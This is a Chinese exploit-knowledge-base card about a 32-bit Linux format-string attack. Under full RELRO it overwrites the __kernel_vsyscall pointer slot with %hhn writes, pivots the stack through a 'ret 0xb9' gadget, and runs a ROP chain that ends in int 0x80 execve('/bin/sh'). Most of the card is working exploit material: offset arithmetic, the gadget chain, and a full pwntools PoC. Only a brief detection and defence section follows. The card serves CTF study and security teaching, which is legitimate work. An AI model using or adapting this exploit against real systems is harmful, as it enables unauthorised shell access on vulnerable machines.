---
id: binary-pwn-format-string-i386-kernel-vsyscall-pointer-overwrite-exit-rop-int80
title: 32 位全 RELRO 格式化字符串且 printf 后立即 exit：用 %hhn 覆盖 __kernel_vsyscall 指针槽（系统调用经 gs:0x10 取它）为 ret 0xb9 抬高栈，ROP 后用 int 0x80 直接 execve 取 shell
type: scenario
domain: binary
path: binary/pwn/format-string
technique: i386-fmtstr-overwrite-kernel-vsyscall-pointer-exit-rop-int80
tags:
- pwn
- format-string
- i386
- linux
- full-relro
- arbitrary-write
- kernel-vsyscall
- rop
- int80
- exit
- exploit-dev
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1526
  verified_at: '2026-12-22T11:16:27+08:00'
  notes: 已对照原文代码与 EXP 核对：do_read 任意读泄 printf@got（0x8049fc8）、leave 的 printf(s) 后立即 exit(0)；RELRO（GOT 不可写）+NX+无 PIE；exit 内 call gs:0x10 取 __kernel_vsyscall，指针槽 syscall_exit_table=printf-0x4a3a0 低 3 字节用 %7$hhn/%8$hhn/%9$hhn 改为 libc_base+0x11b9d2（ret 0xb9）抬栈，esp 与格式化串数据差 0xb0；ROP gadget 偏移（0xe6d32/0x196d7/0x176a2/0x795c0/0x2a755）与 int 0x80 执行 execve（eax=0xb）链、%hhn 宽度算术（+0x100、fire 计入宽度）均与原文一致；标题/别名/正文已无赛事名或题目名。未验证点：PoC 未复跑；13 张外链图未下载，卡未依赖图内细节。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-i386-kernel-vsyscall-pointer-overwrite-exit-rop-int80/
draft: false
kb_aliases:
- kernel_vsyscall 覆盖
- __kernel_vsyscall 指针覆盖
- gs:0x10 覆盖
- syscall 入口覆盖
- printf 后 exit 格式化字符串
- 全 RELRO 32 位格式化字符串
- ret 0xb9 抬高栈
- int 0x80 execve ROP
- syscall_exit_table
- 32 位 exit 劫持 syscall
---

## 一句话结论

32 位 Linux 程序开了 RELRO（GOT 不可写）与 NX、未开 PIE，且在 `printf(s)` 格式化字符串漏洞之后立刻 `exit(0)`、没有可覆盖的返回地址时，可借 `exit()` 内部最终要走 `__kernel_vsyscall` 发起系统调用这一点：用 `%hhn` 把存放 `__kernel_vsyscall` 地址的指针槽（原文记 `syscall_exit_table`，系统调用桩经 `gs:0x10` 取它）低 3 字节改成 libc 里的 `ret 0xb9` gadget，把栈抬高 0xb9 字节落回格式化字符串里布置的 ROP 链；由于 syscall 入口已被劫持、无法再调用 libc 系统调用包装，ROP 链最后用 `int 0x80` 直接执行 `execve("/bin/sh",0,0)` 拿 shell。

## 原理

- **两处漏洞**：`do_read()` 读入一个无符号数后 `printf("%#x\n", *v1)` 打印该地址的 dword（任意读，用来泄露 libc）；`leave()` 读入最多 159 字节到 160 字节栈缓冲区后 `printf(s)`（格式化字符串漏洞）随即 `exit(0)`。
- **保护**：RELRO 使 GOT 只读（不能 GOT 覆盖），NX 使栈不可执行；未开 PIE，代码段地址固定（printf@got 固定 0x8049fc8 = 十进制 134520776）。
- **泄露 libc**：用任意读读出 printf 的真实地址，减去 libc 内 printf 偏移（原文 0x49c80）得 libc 基址，再算 `/bin/sh` 与各 gadget 地址。
- **为什么能劫持**：32 位 glibc 的系统调用桩是 `call *%gs:0x10`（`gs:0x10` 处保存 vDSO 的 `__kernel_vsyscall` 地址，原文调试值 0xb7760cdc），`exit()` 等函数内部最终也走这里。原文把存放该地址的指针槽称为 `**kernel_vsyscall`（地址 = printf 地址 - 0x4a3a0，记作 `syscall_exit_table`；与 printf 的相对偏移固定，但随 OS 版本变化；按内容搜索时另有两处同值但不是该槽）。该槽在可写数据里，RELRO 不保护它。
- **覆盖为 ret 0xb9 抬高栈**：用格式化字符串把该指针槽的低 3 字节改成 libc 里的 gadget 地址（最高字节与其他 libc 地址同为 0xb7，不用改）。原文先覆盖成 `ret 0xb9`（libc_base+0x11b9d2）：系统调用跳到它时 `ret 0xb9` 把 esp 再抬高 0xb9 字节并 ret，正好落回栈上格式化字符串数据区里布置的 ROP 链（原文 esp=0xBFC6C784，格式化串数据在 0xBFC6C834，相差 0xb0）。
- **副作用**：此后所有系统调用都跳到被覆盖的地址，无法再正常调用 libc 的 syscall 包装（read/write 等），所以只能纯 ROP，并最终用 `int 0x80` 直接进内核。
- **逐字节写**：payload 前部放 3 个目标地址（`syscall_exit_table`、+1、+2），再用 `%7$hhn`/`%8$hhn`/`%9$hhn` 逐字节写，`%.Nd` 控制已输出字符数；某字节目标值小于前面累计值时加 0x100 保证低字节正确（如 `rop_addr2 = 0x100 + byte2 - byte1 - 0xd`），并把 ROP 链字面量长度计入宽度。
- **int 0x80 取 shell**：`execve` 的 32 位调用约定 eax=0xb、ebx=文件名、ecx=argv、edx=envp（后两者可为 0）。原文用 libc gadget：`pop ecx; pop ebx; ret`（设 ecx 高字节 0x07 等，使后续 `add al,ch` 成立）、`add al, ch; ret`（把 eax 从 0x4 变 0xb）、`xor edx, edx; pop esi; pop edi; pop ebp; ret`（edx=0、edi=/bin/sh 地址）、`mov ecx, edx; rep stosb; pop edi; ret`（ecx=0）、`int 0x80`。
- **调试**：覆盖前 printf 内部已有多次系统调用；在格式化写地址处与覆盖后的新地址处下断观察栈布局，按 printf 泄露地址动态算偏移（原文 breakpoint = printf - 0x5ba0 + 0xd）。

## 触发条件

- 32 位 x86 Linux，glibc 系统调用经 `gs:0x10`（`__kernel_vsyscall`）发起；有格式化字符串漏洞；RELRO 开（GOT 不可写）、NX 开、无 PIE（或已知代码地址以读 GOT）；
- 程序在 printf 后直接 exit，没有可覆盖的返回地址；
- 能泄露 libc 基址（任意读/格式化字符串泄露），且 `syscall_exit_table` 等偏移与目标 libc/系统版本一致（原文提示偏移与操作系统版本有关）；
- 未启用 seccomp 等禁止 execve 的限制。

## 利用步骤

1. 用任意读泄露 printf 真实地址（读 printf@got），算 libc 基址、`/bin/sh` 与 gadget 地址。
2. 计算 `syscall_exit_table = printf - 0x4a3a0`（按目标 libc/系统核对偏移）。
3. 在格式化字符串前部放目标地址 `syscall_exit_table`、+1、+2，后接 ROP 链数据，再写 `%.Nd%7$hhn`、`%.Nd%8$hhn`、`%.Nd%9$hhn` 把 3 个低字节依次改成 `ret 0xb9` 的地址字节。
4. 触发 printf：exit() 内第一次系统调用跳到 `ret 0xb9`，esp 抬高 0xb9 字节后 ret 进入栈上的 ROP 链。
5. ROP 链：`pop ecx; pop ebx; ret` → `add al, ch; ret` 让 eax=0xb → `xor edx,edx; pop esi; pop edi; pop ebp; ret` 并让 edi=/bin/sh 地址 → `mov ecx,edx; rep stosb; pop edi; ret` 使 ecx=0 → `int 0x80` 执行 execve("/bin/sh",0,0)。

## PoC

原文完整 EXP 的精简（32 位；偏移来自原文环境，需按目标 libc 核对；原文二进制名为 2 字符缩写，此处改称 ./vuln）：

```python
from pwn import *
p = process('./vuln')
libc = ELF('libc.so.6')

# 1) 任意读泄露 printf 真实地址（printf@got = 0x8049fc8 = 134520776）
p.recvuntil('Which address you wanna read:')
p.sendline('134520776')
p.recvuntil("\n")
p_addr = u32(p.recvuntil("\n")[2:-1].decode('hex')[::-1])
libc_base = p_addr - 0x49c80
binsh = libc_base + next(libc.search('/bin/sh'))
syscall_exit_table = p_addr - 0x4a3a0      # **kernel_vsyscall 指针槽（偏移随 OS 版本）
rop = libc_base + 0x11b9d2                 # ret 0xb9

# 2) 逐字节 %hhn 的打印宽度（某字节不够时加 0x100）
r1 = (rop & 0xff) - 0xd
r2 = 0x100 + ((rop >> 8) & 0xff) - r1 - 0xd
r3 = 0x200 + ((rop >> 16) & 0xff) - r2 - r1 - 0xe

payload  = p32(syscall_exit_table) + p32(syscall_exit_table + 1) + p32(syscall_exit_table + 2)
fire  = b'A' + p32(0x90909090) * 2
fire += p32(libc_base + 0xe6d32)   # pop ecx ; pop ebx ; ret
fire += p32(0x01010701) + p32(binsh)
fire += p32(libc_base + 0x196d7)   # add al, ch ; ret   (eax 0x4 -> 0xb)
fire += p32(libc_base + 0x176a2)   # xor edx, edx ; pop esi ; pop edi ; pop ebp ; ret
fire += p32(0x01010101) * 3
fire += p32(libc_base + 0x795c0)   # mov ecx, edx ; rep stosb ; pop edi ; ret
fire += p32(0x01010101)
fire += p32(libc_base + 0x2a755)   # int 0x80
payload += fire
r1 = r1 - len(fire) + 0x100        # fire 字面量也计入 printf 输出宽度
payload += ('%.' + str(r1) + 'd%7$hhn%.' + str(r2) + 'd%8$hhn%.' + str(r3) + 'd%9$hhn').encode()
p.sendline(payload)
p.interactive()
```

## 变体与关联

- 关联：[[binary-pwn-format-string-exit-hook-rtld-global]]（exit 劫持的另一条路：改 `_rtld_global` 锁函数指针为 system，glibc<2.34）；[[binary-pwn-format-string-full-protect-hhn-reenter-rop-staging]]（全保护格式化字符串但可改返回地址重入）；[[binary-pwn-format-string-got-hijack]]（RELRO 未开时 GOT 覆盖）；[[binary-pwn-format-string-one-shot-stack-return-address-two-n-writes]]（直接改返回地址）。
- 关联：`__kernel_vsyscall` 当 syscall gadget 的用法见 [[binary-pwn-stack-ret2vdso-vdso-brute-leak-srop-rt-sigreturn]]；本卡是把存放其地址的指针槽当可写函数指针来劫持。
- 变体：覆盖后无法正常系统调用，故用 `int 0x80` 直接 execve；也可改接 SROP 或其他 `int 0x80` 链。
- 边界：偏移依赖具体 libc/OS 版本（原文提示该偏移与操作系统版本有关）；x64 无 gs:0x10 这套 32 位 sysinfo 机制；seccomp 禁止 execve 时本链不成立。

## 检测与防御

- 检测：格式化字符串漏洞本身（用户输入直接作 printf 格式串、出现 `%n`/`%hhn` 写）；进程向 libc/TCB 数据区写入函数指针；ROP 链出现 `int 0x80` 直接 execve、`ret imm16` 抬高栈后接 libc gadget。
- 防御：用固定格式串（`printf("%s", s)`）消除格式化字符串漏洞；开启 FORTIFY、PIE/ASLR、Full RELRO、NX；seccomp 限制 execve；不把用户可控字符串直接作为格式串。
